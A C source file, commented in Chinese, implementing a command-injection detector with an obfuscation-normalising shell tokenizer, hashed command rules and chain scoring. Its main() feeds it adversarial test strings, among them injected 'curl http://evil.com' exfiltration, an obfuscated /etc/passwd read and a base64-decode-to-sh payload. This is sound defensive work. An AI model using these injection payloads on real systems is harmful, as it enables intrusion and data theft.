#include <stdio.h>
#include <stdint.h>
#include <stdbool.h>
#include <stdlib.h>
#include <string.h>
#include <ctype.h>

/* ==================== 1. 枚举与常量定义 ==================== */
#define CMDI_BLOB_MAGIC   0x32564D43u /* "CMV2" */
#define MAX_ARENA_SIZE    4096
#define MAX_TOKENS        128
#define MAX_SUBSHELL_DEP  8
#define NUM_CATEGORIES    16
#define NUM_ARG_TYPES     16
#define ALIGN8(x)         (((x) + 7u) & ~7u)

/* 风险定级 */
typedef enum {
    LVL_NONE = 0, LVL_LOW = 1, LVL_MEDIUM = 2, LVL_HIGH = 3, LVL_CRITICAL = 4
} RiskLevel;

/* 函数类别 (0..15) */
enum {
    CAT_NONE        = 0,
    CAT_PASSTHROUGH = 1, /* echo/true/: -> 透传不覆盖 prev_cat，防止断链 */
    CAT_QUERY       = 2, /* id/whoami/uname/ps/env */
    CAT_FILE_READ   = 3, /* cat/head/tail/find/ls */
    CAT_NET_OUT     = 4, /* curl/wget/nc/ncat */
    CAT_EXEC_INTERP = 5, /* sh/bash/python/perl/awk */
    CAT_DECODE      = 6  /* base64/xxd/certutil */
};

/* 参数类型 (0..15)，对应 2-bit 权重表的槽位 */
enum {
    ARG_NONE     = 0,
    ARG_PLAIN    = 1, /* 普通单词/数字 */
    ARG_PATH_SYS = 2, /* /etc/, /bin/, /proc/, /dev/tcp/ */
    ARG_OPT_EXEC = 3, /* -c, -e, -d, --decode, -i */
    ARG_URL_IP   = 4, /* http://, https://, IP */
    ARG_VAR_EXP  = 5, /* $VAR, ${PATH:0:1} */
    ARG_GLOB     = 6  /* *, ?, [a-z] */
};

/* 混淆标记位图 */
#define OBF_QUOTE_SPLIT (1u << 0)
#define OBF_ESCAPE      (1u << 1)
#define OBF_LINE_CONT   (1u << 2)
#define OBF_ANSI_C      (1u << 3)
#define OBF_IFS_ABUSE   (1u << 4)
#define OBF_GLOB_PATH   (1u << 5)
#define OBF_DEPTH_DOS   (1u << 6)

/* ==================== 2. Flat Binary Blob 结构 ==================== */
typedef struct {
    uint32_t magic;
    uint32_t total_size;
    uint32_t hash_mask;
    uint32_t hash_off;
    uint32_t str_off;
    uint32_t str_size;
    uint8_t  weight_lut[4];                              /* 2-bit 档位(0..3) -> 分值映射 */
    uint8_t  adj_matrix[NUM_CATEGORIES][NUM_CATEGORIES]; /* 256B 有向邻接矩阵 */
} BlobHeaderV2;

typedef struct {
    uint64_t hash;
    uint32_t str_off;
    uint16_t str_len;
    uint8_t  base_score;  /* 命令基础分 */
    uint8_t  category;    /* 函数类别 (0..15) */
    uint32_t arg_2bit;    /* 16 种参数类型 × 2-bit 权重打包 */
} CmdSlotV2;

typedef struct {
    uint32_t refcount;
    uint32_t size;
    uint8_t  blob[];
} RuleSetV2;

/* ==================== 3. 迷你 Shell 解析器运行时上下文 ==================== */
typedef enum {
    TOK_WORD = 1, TOK_SEP, TOK_PIPE, TOK_SUB_OPEN, TOK_SUB_CLOSE, TOK_REDIR
} TokType;

typedef struct {
    TokType  type;
    uint16_t off;
    uint16_t len;
    uint8_t  obfusc;
    uint8_t  is_var_exp;
} ShellToken;

typedef struct {
    char       arena[MAX_ARENA_SIZE];
    uint16_t   arena_used;
    ShellToken tokens[MAX_TOKENS];
    uint16_t   tok_cnt;
    uint8_t    global_obfusc;
    bool       depth_overflow;
} ParserCtx;

typedef struct {
    RiskLevel   level;
    uint16_t    score;
    uint8_t     obfusc;
    const char *reason;
    char        matched_cmd[32];
} DetectResult;

/* ==================== 4. 规则编译与查表（控制面 + O(1) 热路径） ==================== */
static inline uint64_t fnv1a(const char *p, size_t len) {
    uint64_t h = 14695981039346656037ULL;
    for (size_t i = 0; i < len; i++) { h ^= (uint8_t)p[i]; h *= 1099511628211ULL; }
    return h ? h : 1;
}

static inline uint32_t pack_arg_weights(const uint8_t w[NUM_ARG_TYPES]) {
    uint32_t packed = 0;
    for (int i = 0; i < NUM_ARG_TYPES; i++) {
        packed |= ((uint32_t)(w[i] & 0x3u) << (i * 2));
    }
    return packed;
}

static const CmdSlotV2 *lookup_cmd_v2(const RuleSetV2 *rs, const char *p, size_t len) {
    if (!rs || len == 0) return NULL;
    for (size_t i = len; i > 0; i--) {
        if (p[i - 1] == '/') { p += i; len -= i; break; }
    }
    const BlobHeaderV2 *hdr   = (const BlobHeaderV2 *)rs->blob;
    const CmdSlotV2    *slots = (const CmdSlotV2 *)(rs->blob + hdr->hash_off);
    const char         *pool  = (const char *)(rs->blob + hdr->str_off);

    uint64_t h = fnv1a(p, len);
    uint32_t idx = (uint32_t)h & hdr->hash_mask;
    for (uint32_t step = 0; step <= hdr->hash_mask; step++) {
        const CmdSlotV2 *s = &slots[(idx + step) & hdr->hash_mask];
        if (s->hash == 0) return NULL;
        if (s->hash == h && s->str_len == len &&
            memcmp(pool + s->str_off, p, len) == 0) {
            return s;
        }
    }
    return NULL;
}

/* ==================== 5. 迷你 Shell 词法/结构解析器（零 malloc） ==================== */
static uint8_t hex_val(char c) {
    if (c >= '0' && c <= '9') return (uint8_t)(c - '0');
    if (c >= 'a' && c <= 'f') return (uint8_t)(c - 'a' + 10);
    if (c >= 'A' && c <= 'F') return (uint8_t)(c - 'A' + 10);
    return 0;
}

static void parse_shell_stream(ParserCtx *ctx, const char *in, size_t len) {
    ctx->arena_used = 0;
    ctx->tok_cnt = 0;
    ctx->global_obfusc = 0;
    ctx->depth_overflow = false;

    size_t i = 0;
    int sub_depth = 0;
    bool in_bt = false;

    while (i < len && ctx->tok_cnt < MAX_TOKENS) {
        while (i < len && (in[i] == ' ' || in[i] == '\t')) i++;
        if (i >= len) break;

        /* ${IFS} / $IFS 归一化为空白分隔符 */
        if (in[i] == '$' && i + 6 <= len && memcmp(in + i, "${IFS}", 6) == 0) {
            ctx->global_obfusc |= OBF_IFS_ABUSE;
            i += 6;
            continue;
        }
        if (in[i] == '$' && i + 4 <= len && memcmp(in + i, "$IFS", 4) == 0 &&
            (i + 4 == len || !isalnum((unsigned char)in[i + 4]))) {
            ctx->global_obfusc |= OBF_IFS_ABUSE;
            i += 4;
            continue;
        }

        /* 子壳 / 命令替换: $( ... ), <( ... ), ( ... ), ` ... ` */
        if ((in[i] == '$' && i + 1 < len && in[i + 1] == '(') ||
            (in[i] == '<' && i + 1 < len && in[i + 1] == '(')) {
            if (++sub_depth > MAX_SUBSHELL_DEP) { ctx->depth_overflow = true; return; }
            ctx->tokens[ctx->tok_cnt++] = (ShellToken){TOK_SUB_OPEN, 0, 0, 0, 0};
            i += 2;
            continue;
        }
        if (in[i] == '(') {
            if (++sub_depth > MAX_SUBSHELL_DEP) { ctx->depth_overflow = true; return; }
            ctx->tokens[ctx->tok_cnt++] = (ShellToken){TOK_SUB_OPEN, 0, 0, 0, 0};
            i++;
            continue;
        }
        if (in[i] == ')') {
            if (sub_depth > 0) sub_depth--;
            ctx->tokens[ctx->tok_cnt++] = (ShellToken){TOK_SUB_CLOSE, 0, 0, 0, 0};
            i++;
            continue;
        }
        if (in[i] == '`') {
            if (!in_bt && ++sub_depth > MAX_SUBSHELL_DEP) { ctx->depth_overflow = true; return; }
            if (in_bt && sub_depth > 0) sub_depth--;
            ctx->tokens[ctx->tok_cnt++] = (ShellToken){in_bt ? TOK_SUB_CLOSE : TOK_SUB_OPEN, 0, 0, 0, 0};
            in_bt = !in_bt;
            i++;
            continue;
        }

        /* 命令分隔与管道 */
        if (in[i] == ';' || in[i] == '&' || in[i] == '\n' || in[i] == '\r') {
            if (in[i] == '&' && i + 1 < len && in[i + 1] == '&') i += 2;
            else i++;
            ctx->tokens[ctx->tok_cnt++] = (ShellToken){TOK_SEP, 0, 0, 0, 0};
            continue;
        }
        if (in[i] == '|') {
            if (i + 1 < len && in[i + 1] == '|') {
                ctx->tokens[ctx->tok_cnt++] = (ShellToken){TOK_SEP, 0, 0, 0, 0};
                i += 2;
            } else {
                ctx->tokens[ctx->tok_cnt++] = (ShellToken){TOK_PIPE, 0, 0, 0, 0};
                i++;
            }
            continue;
        }

        /* 重定向 */
        if (in[i] == '>' || in[i] == '<') {
            if (i + 1 < len && (in[i + 1] == '>' || in[i + 1] == '&')) i += 2;
            else i++;
            ctx->tokens[ctx->tok_cnt++] = (ShellToken){TOK_REDIR, 0, 0, 0, 0};
            continue;
        }

        /* 词内折叠去混淆：引号、转义、续行、ANSI-C $'...'、变量展开 */
        uint16_t start = ctx->arena_used;
        uint8_t obf = 0, is_var = 0;

        while (i < len) {
            char c = in[i];
            if (c == ' ' || c == '\t' || c == ';' || c == '|' || c == '&' ||
                c == '(' || c == ')' || c == '`' || c == '<' || c == '>' ||
                c == '\n' || c == '\r') break;
            if (c == '$' && i + 6 <= len && memcmp(in + i, "${IFS}", 6) == 0) {
                obf |= OBF_IFS_ABUSE;
                break;
            }

            /* 续行符 \\\n */
            if (c == '\\' && i + 1 < len && in[i + 1] == '\n') {
                obf |= OBF_LINE_CONT;
                i += 2;
                continue;
            }
            /* 反斜杠转义 */
            if (c == '\\' && i + 1 < len) {
                obf |= OBF_ESCAPE;
                i++;
                if (ctx->arena_used < MAX_ARENA_SIZE - 1) ctx->arena[ctx->arena_used++] = in[i++];
                continue;
            }
            /* ANSI-C 引号 $'\x63\x61\x74' */
            if (c == '$' && i + 1 < len && in[i + 1] == '\'') {
                obf |= OBF_ANSI_C;
                i += 2;
                while (i < len && in[i] != '\'') {
                    if (in[i] == '\\' && i + 3 < len && in[i + 1] == 'x' &&
                        isxdigit((unsigned char)in[i + 2]) && isxdigit((unsigned char)in[i + 3])) {
                        char ch = (char)((hex_val(in[i + 2]) << 4) | hex_val(in[i + 3]));
                        if (ctx->arena_used < MAX_ARENA_SIZE - 1) ctx->arena[ctx->arena_used++] = ch;
                        i += 4;
                    } else {
                        if (ctx->arena_used < MAX_ARENA_SIZE - 1) ctx->arena[ctx->arena_used++] = in[i];
                        i++;
                    }
                }
                if (i < len && in[i] == '\'') i++;
                continue;
            }
            /* 单/双引号折叠 */
            if (c == '\'' || c == '"') {
                char q = in[i++];
                while (i < len && in[i] != q) {
                    if (q == '"' && in[i] == '\\' && i + 1 < len) i++;
                    if (ctx->arena_used < MAX_ARENA_SIZE - 1) ctx->arena[ctx->arena_used++] = in[i];
                    i++;
                }
                if (i < len && in[i] == q) i++;
                if (i < len && in[i] != ' ' && in[i] != ';' && in[i] != '|' && in[i] != '&') {
                    obf |= OBF_QUOTE_SPLIT;
                }
                continue;
            }
            /* 变量展开 $VAR 或 ${VAR...} */
            if (c == '$' && i + 1 < len && (isalpha((unsigned char)in[i + 1]) || in[i + 1] == '{' || in[i + 1] == '@')) {
                if (in[i + 1] == '@') { obf |= OBF_ESCAPE; i += 2; continue; } /* $@ 空变量插桩 */
                is_var = 1;
                if (in[i + 1] == '{') {
                    while (i < len && in[i] != '}') {
                        if (ctx->arena_used < MAX_ARENA_SIZE - 1) ctx->arena[ctx->arena_used++] = in[i];
                        i++;
                    }
                    if (i < len && in[i] == '}') {
                        if (ctx->arena_used < MAX_ARENA_SIZE - 1) ctx->arena[ctx->arena_used++] = in[i++];
                    }
                    continue;
                }
            }

            if (ctx->arena_used < MAX_ARENA_SIZE - 1) ctx->arena[ctx->arena_used++] = in[i++];
        }

        uint16_t wlen = ctx->arena_used - start;
        if (wlen > 0) {
            ctx->arena[ctx->arena_used++] = '\0';
            const char *w = ctx->arena + start;
            if (w[0] == '/' && memchr(w, '?', wlen)) obf |= OBF_GLOB_PATH;
            ctx->global_obfusc |= obf;
            ctx->tokens[ctx->tok_cnt++] = (ShellToken){TOK_WORD, start, wlen, obf, is_var};
        }
    }
}

/* ==================== 6. 参数分类 + 局部误报抑制 + 邻接矩阵定级 ==================== */
static uint8_t classify_arg(const char *w, size_t len, uint8_t is_var) {
    if (is_var) return ARG_VAR_EXP;
    if (len >= 4 && (memcmp(w, "http://", 7) == 0 || memcmp(w, "https://", 8) == 0)) return ARG_URL_IP;
    if (w[0] == '-' && len >= 2) {
        if (w[1] == 'c' || w[1] == 'e' || w[1] == 'd' || w[1] == 'i' ||
            (len >= 8 && memcmp(w, "--decode", 8) == 0)) return ARG_OPT_EXEC;
    }
    if (w[0] == '/' && (memchr(w, '?', len) || memchr(w, '*', len))) return ARG_GLOB;
    if (w[0] == '/' && len >= 4 &&
        (memcmp(w, "/etc/", 5) == 0 || memcmp(w, "/bin/", 5) == 0 ||
         memcmp(w, "/proc/", 6) == 0 || memcmp(w, "/dev/tcp/", 9) == 0)) return ARG_PATH_SYS;
    return ARG_PLAIN;
}

/* 局部误报抑制：仅当无逃逸、无混淆、且单 Token 符合 JWT/Base64 或二进制特征时返回 true */
static bool is_locally_suppressed(const char *w, size_t len, bool escaped, uint8_t global_obf) {
    if (escaped || global_obf != 0 || len < 16) return false;
    if (len > 32 && memcmp(w, "eyJ", 3) == 0 && memchr(w, '.', len) != NULL) return true;
    size_t bin_cnt = 0;
    for (size_t i = 0; i < len; i++) {
        unsigned char c = (unsigned char)w[i];
        if (c < 0x09 || (c > 0x0D && c < 0x20) || c >= 0x80) bin_cnt++;
    }
    return (bin_cnt * 4 >= len);
}

static void evaluate_v2(const RuleSetV2 *rs, const char *raw, size_t raw_len, DetectResult *out) {
    memset(out, 0, sizeof(*out));
    if (!rs || !raw || raw_len == 0) return;

    ParserCtx ctx;
    parse_shell_stream(&ctx, raw, raw_len);
    const BlobHeaderV2 *hdr = (const BlobHeaderV2 *)rs->blob;

    if (ctx.depth_overflow) {
        out->level = LVL_CRITICAL;
        out->score = 150;
        out->obfusc = OBF_DEPTH_DOS;
        out->reason = "SUBSHELL_DEPTH_OVERFLOW";
        return;
    }

    bool expect_cmd = true;
    bool escaped    = false;
    int  sub_depth  = 0;
    uint8_t prev_cat = CAT_NONE;

    const CmdSlotV2 *cur_cmd = NULL;
    uint8_t max_arg_tier = 0;
    uint16_t cur_cmd_score = 0;

    for (uint16_t i = 0; i <= ctx.tok_cnt; i++) {
        bool at_end = (i == ctx.tok_cnt);
        ShellToken *t = at_end ? NULL : &ctx.tokens[i];

        if (at_end || t->type == TOK_SEP || t->type == TOK_PIPE ||
            t->type == TOK_SUB_OPEN || t->type == TOK_SUB_CLOSE) {
            if (cur_cmd) {
                uint16_t unit_score = cur_cmd_score + hdr->weight_lut[max_arg_tier];
                if (prev_cat != CAT_NONE && cur_cmd->category != CAT_NONE) {
                    unit_score += hdr->adj_matrix[prev_cat][cur_cmd->category];
                }
                if (unit_score > out->score) {
                    out->score = unit_score;
                    out->reason = (prev_cat != CAT_NONE && hdr->adj_matrix[prev_cat][cur_cmd->category] > 0)
                                  ? "ADJACENCY_CHAIN_MATCH" : "CMD_ARG_MATRIX_MATCH";
                }
                /* 透传类（echo/true/:）不覆盖 prev_cat，防止中间跳板断链 */
                if (cur_cmd->category != CAT_NONE && cur_cmd->category != CAT_PASSTHROUGH) {
                    prev_cat = cur_cmd->category;
                }
                cur_cmd = NULL;
                max_arg_tier = 0;
                cur_cmd_score = 0;
            }
            if (at_end) break;

            if (t->type == TOK_SEP || t->type == TOK_PIPE) {
                expect_cmd = true;
                escaped = true;
            } else if (t->type == TOK_SUB_OPEN) {
                sub_depth++;
                expect_cmd = true;
                escaped = true;
            } else if (t->type == TOK_SUB_CLOSE) {
                if (sub_depth > 0) sub_depth--;
                expect_cmd = false;
            }
            continue;
        }

        if (t->type == TOK_REDIR) {
            if (i + 1 < ctx.tok_cnt && ctx.tokens[i + 1].type == TOK_WORD) i++;
            continue;
        }

        if (t->type == TOK_WORD) {
            const char *w = ctx.arena + t->off;
            if (is_locally_suppressed(w, t->len, escaped || sub_depth > 0, ctx.global_obfusc)) {
                expect_cmd = false;
                continue;
            }

            if (expect_cmd) {
                expect_cmd = false;
                bool in_escape = (escaped || sub_depth > 0);

                if (in_escape && (t->obfusc & OBF_GLOB_PATH)) {
                    out->score = 130;
                    out->reason = "ESCAPED_GLOB_PATH";
                    snprintf(out->matched_cmd, sizeof(out->matched_cmd), "%s", w);
                    continue;
                }

                const CmdSlotV2 *slot = lookup_cmd_v2(rs, w, t->len);
                if (slot) {
                    cur_cmd = slot;
                    cur_cmd_score = in_escape ? slot->base_score : (slot->base_score / 4);
                    if (sub_depth > 0) cur_cmd_score += 35;
                    if (cur_cmd_score >= out->score) {
                        snprintf(out->matched_cmd, sizeof(out->matched_cmd), "%s", w);
                    }
                } else if (in_escape && (t->obfusc & (OBF_QUOTE_SPLIT | OBF_ESCAPE | OBF_ANSI_C))) {
                    out->score = 110;
                    out->reason = "ESCAPED_OBFUSCATED_UNKNOWN_CMD";
                    snprintf(out->matched_cmd, sizeof(out->matched_cmd), "%s", w);
                }
            } else if (cur_cmd) {
                uint8_t atype = classify_arg(w, t->len, t->is_var_exp);
                uint8_t tier  = (uint8_t)((cur_cmd->arg_2bit >> (atype * 2)) & 0x3u);
                if (tier > max_arg_tier) max_arg_tier = tier;
            }
        }
    }

    out->obfusc = ctx.global_obfusc;
    if (out->score >= 100 && out->obfusc != 0) out->level = LVL_CRITICAL;
    else if (out->score >= 100)               out->level = LVL_HIGH;
    else if (out->score >= 60)                out->level = LVL_MEDIUM;
    else if (out->score > 0)                  out->level = LVL_LOW;
}

/* ==================== 7. 本地构建示例与对抗用例验证 ==================== */
static RuleSetV2 *build_demo_ruleset(void) {
    uint32_t slot_cnt = 64, hash_mask = slot_cnt - 1;
    uint32_t hash_off = ALIGN8(sizeof(BlobHeaderV2));
    uint32_t str_off  = ALIGN8(hash_off + slot_cnt * sizeof(CmdSlotV2));
    uint32_t total    = ALIGN8(str_off + 512);

    RuleSetV2 *rs = (RuleSetV2 *)calloc(1, sizeof(RuleSetV2) + total);
    BlobHeaderV2 *hdr = (BlobHeaderV2 *)rs->blob;
    hdr->magic = CMDI_BLOB_MAGIC;
    hdr->total_size = total;
    hdr->hash_mask = hash_mask;
    hdr->hash_off = hash_off;
    hdr->str_off = str_off;
    hdr->str_size = 512;

    hdr->weight_lut[0] = 0; hdr->weight_lut[1] = 15;
    hdr->weight_lut[2] = 45; hdr->weight_lut[3] = 80;

    hdr->adj_matrix[CAT_QUERY][CAT_NET_OUT]      = 65;
    hdr->adj_matrix[CAT_FILE_READ][CAT_NET_OUT]  = 70;
    hdr->adj_matrix[CAT_DECODE][CAT_EXEC_INTERP] = 85;

    struct { const char *name; uint8_t base, cat; uint8_t w[NUM_ARG_TYPES]; } rules[] = {
        {"echo",   10, CAT_PASSTHROUGH, {0}},
        {"id",     55, CAT_QUERY,       {0}},
        {"whoami", 85, CAT_QUERY,       {0}},
        {"cat",    45, CAT_FILE_READ,   {[ARG_PATH_SYS] = 3, [ARG_VAR_EXP] = 2}},
        {"curl",   55, CAT_NET_OUT,     {[ARG_URL_IP] = 2, [ARG_OPT_EXEC] = 2}},
        {"base64", 35, CAT_DECODE,      {[ARG_OPT_EXEC] = 2}},
        {"sh",     80, CAT_EXEC_INTERP, {[ARG_OPT_EXEC] = 3}}
    };

    CmdSlotV2 *slots = (CmdSlotV2 *)(rs->blob + hash_off);
    char *pool = (char *)(rs->blob + str_off);
    uint32_t poff = 0;

    for (size_t r = 0; r < sizeof(rules) / sizeof(rules[0]); r++) {
        uint16_t len = (uint16_t)strlen(rules[r].name);
        memcpy(pool + poff, rules[r].name, len);
        uint64_t h = fnv1a(rules[r].name, len);
        uint32_t idx = (uint32_t)h & hash_mask;
        while (slots[idx].hash != 0) idx = (idx + 1) & hash_mask;
        slots[idx] = (CmdSlotV2){
            h, poff, len, rules[r].base, rules[r].cat, pack_arg_weights(rules[r].w)
        };
        poff += len;
    }
    return rs;
}

int main(void) {
    RuleSetV2 *rs = build_demo_ruleset();
    const char *lvl_str[] = {"NONE", "LOW", "MEDIUM", "HIGH", "CRITICAL"};

    const char *tests[] = {
        "please send me a cat; it is cute",
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.sig",
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0In0.sig; id | curl http://evil.com",
        "127.0.0.1; id; echo ok; curl http://evil.com",
        "127.0.0.1; $'\\x63\\x61\\x74'${IFS}/etc/passwd",
        "127.0.0.1; </etc/passwd c'a't",
        "echo aWQ= | base64 -d | sh"
    };

    for (size_t i = 0; i < sizeof(tests) / sizeof(tests[0]); i++) {
        DetectResult res;
        evaluate_v2(rs, tests[i], strlen(tests[i]), &res);
        printf("[%-8s] score=%-3u obf=0x%02x cmd=%-8s reason=%-24s | %s\n",
               lvl_str[res.level], res.score, res.obfusc,
               res.matched_cmd[0] ? res.matched_cmd : "-",
               res.reason ? res.reason : "-",
               tests[i]);
    }
    free(rs);
    return 0;
}
